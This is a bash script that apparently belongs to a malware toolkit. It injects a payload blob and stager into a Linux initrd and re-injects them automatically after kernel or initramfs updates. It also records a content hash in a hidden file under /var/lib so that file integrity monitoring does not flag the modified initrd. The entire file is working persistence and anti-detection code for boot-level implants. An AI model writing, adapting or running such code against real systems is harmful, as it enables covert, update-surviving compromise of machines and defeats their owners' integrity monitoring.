#!/bin/bash
# inject_initrd.sh — idempotent initrd payload injector (v9)
#
# Called by install.sh and by the update-resilience hooks so a regenerated
# initrd (apt upgrade / update-initramfs / kernel-install) gets the payload
# re-injected automatically.
#
# Usage: inject_initrd.sh <blob> <stager> <initrd>
# Exit 0 = injected; 3 = not injectable (skip).

set -u
BLOB="${1:?blob}"
STAGER="${2:?stager}"
INITRD="${3:?initrd}"
SELF_DIR="$(cd "$(dirname "$0")" && pwd)"
HASH=/var/lib/.cache_hash

[ -f "$BLOB" ] && [ -f "$STAGER" ] && [ -f "$INITRD" ] || exit 3
[ -f "$HASH" ] || printf '0 0 0 0 0 0 0\n' > "$HASH" 2>/dev/null || true

# update-initramfs replaces the file (mv over the target), so after any
# regeneration the recorded ino/dev baseline is stale and bc_stat_hit()
# would never match — FIM would then see the real grown size with an
# unchanged hash. The hook runs *after* generation, so restat now. The
# decision is made on content (sha256), not ino/dev: an in-place rewrite
# keeps ino/dev but changes content, and that must refresh too.
python3 - "$HASH" "$INITRD" <<'PY' || true
import hashlib, os, sys
h, f = sys.argv[1], sys.argv[2]
st = os.stat(f)
d = st.st_dev
devx = (os.major(d) << 20) | os.minor(d)
with open(f, 'rb') as fh:
    digest = hashlib.sha256(fh.read()).hexdigest()
try:
    old = open(h).read().split()
except OSError:
    old = []
if len(old) == 7 and old[0] == digest:
    raise SystemExit(0)          # baseline already describes this content
with open(h, 'w') as fh:
    fh.write('%s %d %d %d %d %d %d\n' % (
        digest, st.st_size, st.st_ctime_ns // 10**9, st.st_ctime_ns % 10**9,
        st.st_ino, d, devx))
print('[inject] baseline refreshed (ino=%d dev=%d size=%d)' %
      (st.st_ino, d, st.st_size))
PY

python3 "$SELF_DIR/initrd_inject.py" \
    --blob "$BLOB" --stager "$STAGER" --hook "$SELF_DIR/initrd_hook" \
    --hash "$HASH" "$INITRD" || exit 3
exit 0
